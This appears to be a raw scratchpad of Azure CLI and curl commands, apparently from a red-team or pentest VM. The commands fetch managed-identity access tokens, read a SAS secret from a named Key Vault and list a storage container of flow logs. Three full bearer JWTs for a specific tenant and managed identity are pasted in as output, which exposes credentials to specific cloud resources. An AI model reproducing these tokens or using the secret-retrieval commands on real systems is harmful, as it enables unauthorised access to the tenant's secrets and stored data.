"https://vz-it-np-k20v-e-kv.vault.azure.net/secrets/K20V-SAS?api-version=7.4" | jq -r '.value'

# Get Storage-specific token if needed
export STG_TOKEN=$(az account get-access-token --resource https://storage.azure.com/ --query accessToken -o tsv)

curl -s -X GET -H "Authorization: Bearer $STG_TOKEN" \
-H "x-ms-version: 2019-12-12" \
"https://vzitnpk20vegzsa.blob.core.windows.net/insights-logs-flowlogflowevent?restype=container&comp=list"




az account get-access-token --resource https://vault.azure.net --query "accessToken" -o tsv
eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsIng1dCI6IlUxc1g4WUZIUzdaNlZsN1ZITEl6VGVqYnZqMCIsImtpZCI6IlUxc1g4WUZIUzdaNlZsN1ZITEl6VGVqYnZqMCJ9.eyJhdWQiOiJjZmE4YjMzOS04MmEyLTQ3MWEtYTNjOS0wZmMwYmU3YTQwOTMiLCJpc3MiOiJodHRwczovL3N0cy53aW5kb3dzLm5ldC9lNDMyMTk5Ni02MWFjLTQ2M2MtYmIxZi03ZjU4MjhiZDNmMzYvIiwiaWF0IjoxNzc2Njg4MzY2LCJuYmYiOjE3NzY2ODgzNjYsImV4cCI6MTc3Njc3NTA2NiwiYWlvIjoiazJaZ1lQaXd0ZTc2SDhHTlpndmxWYis3cTluVUsyazkyeU55U3Uyc2dDajd0bVBaMCtVQSIsImFwcGlkIjoiNWVkN2U0NzktNTg2ZS00YzYzLWFiNGItMWJlMWJkMDIxOTY0IiwiYXBwaWRhY3IiOiIyIiwiZ3JvdXBzIjpbIjM3Nzk4ZjFkLWEyNDEtNDA2Ni04NTZiLThmOWU1NmFkYmY3ZiJdLCJpZHAiOiJodHRwczovL3N0cy53aW5kb3dzLm5ldC9lNDMyMTk5Ni02MWFjLTQ2M2MtYmIxZi03ZjU4MjhiZDNmMzYvIiwiaWR0eXAiOiJhcHAiLCJvaWQiOiI5NWU5NjM2Ni1lNDYwLTQ3NjEtYWM4OS01MGYxNzNkZDA5MmIiLCJyaCI6IjEuQUJjQWxoa3k1S3hoUEVhN0gzOVlLTDBfTmptenFNLWlnaHBIbzhrUHdMNTZRSk1BQUFBWEFBLiIsInN1YiI6Ijk1ZTk2MzY2LWU0NjAtNDc2MS1hYzg5LTUwZjE3M2RkMDkyYiIsInRpZCI6ImU0MzIxOTk2LTYxYWMtNDYzYy1iYjFmLTdmNTgyOGJkM2YzNiIsInV0aSI6IlFQMThGR1JHdWtDcFNYOE1uVzFCQUEiLCJ2ZXIiOiIxLjAiLCJ4bXNfYWN0X2ZjdCI6IjMgOSIsInhtc19hel9yaWQiOiIvc3Vic2NyaXB0aW9ucy9jYmI3ZjA2Ny0yM2JhLTQyNDctYjk5NS02ZTY4NDhlMGVlYzMvcmVzb3VyY2Vncm91cHMvdnotaXQtbnAtazIwdi1kZXYtcmVkdGVhbS9wcm92aWRlcnMvTWljcm9zb2Z0LkNvbXB1dGUvdmlydHVhbE1hY2hpbmVzLzAxazIwdnBlbnRzdHZtMyIsInhtc19mdGQiOiI0SzdaRzhjbzh4OTNleWtDZDZvN1lVUDN4MXNiQmZjTmMyUF90V1F3OG9VQmRYTmxZWE4wTWkxa2MyMXoiLCJ4bXNfaWRyZWwiOiI3IDE0IiwieG1zX21pcmlkIjoiL3N1YnNjcmlwdGlvbnMvY2JiN2YwNjctMjNiYS00MjQ3LWI5OTUtNmU2ODQ4ZTBlZWMzL3Jlc291cmNlZ3JvdXBzL3Z6LWl0LW5wLWsyMHYtZGV2LWVhc3R1czItYXBwLXJnL3Byb3ZpZGVycy9NaWNyb3NvZnQuTWFuYWdlZElkZW50aXR5L3VzZXJBc3NpZ25lZElkZW50aXRpZXMvdnppdG5wazIwdmRldmVtaSIsInhtc19yZCI6IjAuNDJMbFlCSmlGQmNTNGVBVUVnakwwWDdNSHJyVVo1a2pveUpEeWt0bUlSRU9iaUdCV0VfN3c2VjNWaTF5MjJ0LTVwWFU3QmNBIiwieG1zX3N1Yl9mY3QiOiIzIDkifQ.IPERMjwzg88KGkahmJf63l3S8Kg6t87D95vHSk_RPTvcP56LiGxESpe1b5Q8nL4vh-pJxEhdhuKbF3p_9aggeLJLPZMaOhQgWfabpCnoq4I4wfQm4yJqmDaRFRiUq0pgCr6seq_kM9jbg--xjdQxtMgC_3UCVx_QkbUw7S7bw2lfCvGTb1iasb8vBDyypdQsex6SbsmDIja8R4hF4mjQ2NVpSdrmXAKq1j6ExUdkbXXeUimvd3KO-RM0KAgd6a9IqKihR5VAT_OXi1C0leUcRkIJ7B7c9gBKJtH92FErfiZ2olZw84yAJtgWVK6fMUWO5wixDhLXs5LC0Owj1mqtiw


az account get-access-token --resource https://storage.azure.com/ --query accessToken -o tsv
eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsIng1dCI6IlUxc1g4WUZIUzdaNlZsN1ZITEl6VGVqYnZqMCIsImtpZCI6IlUxc1g4WUZIUzdaNlZsN1ZITEl6VGVqYnZqMCJ9.eyJhdWQiOiJodHRwczovL3N0b3JhZ2UuYXp1cmUuY29tLyIsImlzcyI6Imh0dHBzOi8vc3RzLndpbmRvd3MubmV0L2U0MzIxOTk2LTYxYWMtNDYzYy1iYjFmLTdmNTgyOGJkM2YzNi8iLCJpYXQiOjE3NzY2OTEwOTgsIm5iZiI6MTc3NjY5MTA5OCwiZXhwIjoxNzc2Nzc3Nzk4LCJhaW8iOiJBU1FBMi84YkFBQUF5Vk5QNVBoamllRUNodHRkR1BDckk2elZuVDA3RWlxbXZNd2FmWjNxUVprPSIsImFwcGlkIjoiNWVkN2U0NzktNTg2ZS00YzYzLWFiNGItMWJlMWJkMDIxOTY0IiwiYXBwaWRhY3IiOiIyIiwiZ3JvdXBzIjpbIjM3Nzk4ZjFkLWEyNDEtNDA2Ni04NTZiLThmOWU1NmFkYmY3ZiJdLCJpZHAiOiJodHRwczovL3N0cy53aW5kb3dzLm5ldC9lNDMyMTk5Ni02MWFjLTQ2M2MtYmIxZi03ZjU4MjhiZDNmMzYvIiwiaWR0eXAiOiJhcHAiLCJvaWQiOiI5NWU5NjM2Ni1lNDYwLTQ3NjEtYWM4OS01MGYxNzNkZDA5MmIiLCJyaCI6IjEuQVJjQWxoa3k1S3hoUEVhN0gzOVlLTDBfTm9HbUJ1VFU4NmhDa0xiQ3NDbEpldkVBQUFBWEFBLiIsInN1YiI6Ijk1ZTk2MzY2LWU0NjAtNDc2MS1hYzg5LTUwZjE3M2RkMDkyYiIsInRpZCI6ImU0MzIxOTk2LTYxYWMtNDYzYy1iYjFmLTdmNTgyOGJkM2YzNiIsInV0aSI6IkdTR0pNSDAyQ1UyOHF0M3ZjaEVsQUEiLCJ2ZXIiOiIxLjAiLCJ4bXNfYWNiIjpbImpYSk9tQmtlRTV5bWs2VUNBc1k0c05Qa2d2TzFROVdxQWdpYkw1TmZKcWc9Il0sInhtc19hY3RfZmN0IjoiMyA5IiwieG1zX2F6X3JpZCI6Ii9zdWJzY3JpcHRpb25zL2NiYjdmMDY3LTIzYmEtNDI0Ny1iOTk1LTZlNjg0OGUwZWVjMy9yZXNvdXJjZWdyb3Vwcy92ei1pdC1ucC1rMjB2LWRldi1yZWR0ZWFtL3Byb3ZpZGVycy9NaWNyb3NvZnQuQ29tcHV0ZS92aXJ0dWFsTWFjaGluZXMvMDFrMjB2cGVudHN0dm0zIiwieG1zX2Z0ZCI6IjlSMUJSSzVhazZsamsxQTVkNmFHcTl0THdTTnN0UEFpd0RFN1licnBQaElCZFhObFlYTjBNaTFrYzIxeiIsInhtc19pZHJlbCI6IjcgMTQiLCJ4bXNfbWlyaWQiOiIvc3Vic2NyaXB0aW9ucy9jYmI3ZjA2Ny0yM2JhLTQyNDctYjk5NS02ZTY4NDhlMGVlYzMvcmVzb3VyY2Vncm91cHMvdnotaXQtbnAtazIwdi1kZXYtZWFzdHVzMi1hcHAtcmcvcHJvdmlkZXJzL01pY3Jvc29mdC5NYW5hZ2VkSWRlbnRpdHkvdXNlckFzc2lnbmVkSWRlbnRpdGllcy92eml0bnBrMjB2ZGV2ZW1pIiwieG1zX3JkIjoiMC5BVWtBdHY4S0JRZ0NFZ0VYRWhRSUNSSVF6Vkt3T0Y3MG9rT1VFUEx3YWlDTUd4SVVDQWdTRUlHbUJ1VFU4NmhDa0xiQ3NDbEpldkVTRkFnTEVoQW45dFM5SlNFN1V0YlR4Ulk0SE95RCIsInhtc19zdWJfZmN0IjoiMyA5In0.Gy5SSKzvWNJrJQ7bYZiKnb2QKXJyiSr4HXLE83KohNvHMgteIkZPyoq1p_vA7uyLSrCT8XleeeseYTib_6qJjnT6mwjtUEn9Ujha3cAlM3oPm87H5WuCccttPcxf3t2gBFbnKIZyxUatO5EhPw2ITX8TrWbgpxHPkmRp8ybg0aco4RFVZ7_Cl82gkNdEnykOsR14UsbYb60NMH9diTSDUQZhH1d-PJ3fREQqOxO_qGAeO2f274ZHGIsCdUNko8IxUEO5QYX1m7nD8X6z-B68ie58qsXE1g-jp_Ti0boip-6tRonReHbaoY-RY6-nnnSwP1tsXyFzc0eu9SUAkMiZ9A




"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsIng1dCI6IlUxc1g4WUZIUzdaNlZsN1ZITEl6VGVqYnZqMCIsImtpZCI6IlUxc1g4WUZIUzdaNlZsN1ZITEl6VGVqYnZqMCJ9.eyJhdWQiOiJodHRwczovL21hbmFnZW1lbnQuYXp1cmUuY29tLyIsImlzcyI6Imh0dHBzOi8vc3RzLndpbmRvd3MubmV0L2U0MzIxOTk2LTYxYWMtNDYzYy1iYjFmLTdmNTgyOGJkM2YzNi8iLCJpYXQiOjE3NzY2OTIxNjYsIm5iZiI6MTc3NjY5MjE2NiwiZXhwIjoxNzc2Nzc4ODY2LCJhaW8iOiJBV1FBbS84YkFBQUFmQVZaWUtSQkY5WHFNcklZYkNPSVZBTjVyNFF6YXFPNFZRRlBVYUJGVC9FQkxhSEpSdUl4aVo0WUhyUXVOd2JxK2dJNjNGdXZNcUdRcDZXYVZXdXA5K2VEZWUvSjFWeFNBZjBxZEhFU0ZERzBhQXdCQWwwTEc1YTRCUUJJTkVFWCIsImFwcGlkIjoiNWVkN2U0NzktNTg2ZS00YzYzLWFiNGItMWJlMWJkMDIxOTY0IiwiYXBwaWRhY3IiOiIyIiwiZ3JvdXBzIjpbIjM3Nzk4ZjFkLWEyNDEtNDA2Ni04NTZiLThmOWU1NmFkYmY3ZiJdLCJpZHAiOiJodHRwczovL3N0cy53aW5kb3dzLm5ldC9lNDMyMTk5Ni02MWFjLTQ2M2MtYmIxZi03ZjU4MjhiZDNmMzYvIiwiaWR0eXAiOiJhcHAiLCJvaWQiOiI5NWU5NjM2Ni1lNDYwLTQ3NjEtYWM4OS01MGYxNzNkZDA5MmIiLCJyaCI6IjEuQVJjQWxoa3k1S3hoUEVhN0gzOVlLTDBfTmtaSWYza0F1dGRQdWtQYXdmajJNQk1BQUFBWEFBLiIsInN1YiI6Ijk1ZTk2MzY2LWU0NjAtNDc2MS1hYzg5LTUwZjE3M2RkMDkyYiIsInRpZCI6ImU0MzIxOTk2LTYxYWMtNDYzYy1iYjFmLTdmNTgyOGJkM2YzNiIsInV0aSI6InUtVlVxb2tadUVpSW5wZnlpaEktQUEiLCJ2ZXIiOiIxLjAiLCJ3aWRzIjpbIjg4ZDhlM2UzLThmNTUtNGExZS05NTNhLTliOTg5OGI4ODc2YiIsIjA5OTdhMWQwLTBkMWQtNGFjYi1iNDA4LWQ1Y2E3MzEyMWU5MCJdLCJ4bXNfYWN0X2ZjdCI6IjMgOSIsInhtc19hel9yaWQiOiIvc3Vic2NyaXB0aW9ucy9jYmI3ZjA2Ny0yM2JhLTQyNDctYjk5NS02ZTY4NDhlMGVlYzMvcmVzb3VyY2Vncm91cHMvdnotaXQtbnAtazIwdi1kZXYtcmVkdGVhbS9wcm92aWRlcnMvTWljcm9zb2Z0LkNvbXB1dGUvdmlydHVhbE1hY2hpbmVzLzAxazIwdnBlbnRzdHZtMyIsInhtc19mdGQiOiJRZkg4RU84QWd3dkRFRzlHay1yS1hOc0VUd05jS0NfZnctbW00NEM4eXJRQmRYTmxZWE4wTWkxa2MyMXoiLCJ4bXNfaWRyZWwiOiI3IDEyIiwieG1zX21pcmlkIjoiL3N1YnNjcmlwdGlvbnMvY2JiN2YwNjctMjNiYS00MjQ3LWI5OTUtNmU2ODQ4ZTBlZWMzL3Jlc291cmNlZ3JvdXBzL3Z6LWl0LW5wLWsyMHYtZGV2LWVhc3R1czItYXBwLXJnL3Byb3ZpZGVycy9NaWNyb3NvZnQuTWFuYWdlZElkZW50aXR5L3VzZXJBc3NpZ25lZElkZW50aXRpZXMvdnppdG5wazIwdmRldmVtaSIsInhtc19yZCI6IjAuQVVrQXR2OEtCUWdDRWdFWEVoUUlDUklReWF0RGFYWk9Wa21OdVZBclZwT19oeElVQ0FnU0VFWklmM2tBdXRkUHVrUGF3ZmoyTUJNU0ZBZ0xFaEQtQTVyYTQxUFNpUnczN1VhRUtRdEkiLCJ4bXNfc3ViX2ZjdCI6IjMgOSIsInhtc190Y2R0IjoiMTQ0NjI1NzY2MSJ9.Utpuanin9ofrg6v7tn46OXhHjZo5OBfj5rpS_Fyll-bpUAuxaKhdabeu0HbELPDAFT_d6GFTSlqxG_4FtGhlVMfn6667asNdf1FrguHbIe9WADqNfeKVBQRExSyx1ma8cUaEvqxGf_tOE6zrAdXJ7nWXbfMUM_6tk3QTdY03yAmHgkyDNs5YiwLtapmW0TSsmp-Z7hO9S4kI3B6djsp8HGw4n3GwrnHYul0nSEaS9CdEIc4n9SQa2R_VP68CCtxQ3Vz_RKX7YeMddxKhcW-Q5F-NU3FYxo7OUFgoNHmXurxWP4YQ4carQu7bTbJjIy3f8sINWoGB4Iot5zxgnmwo9w

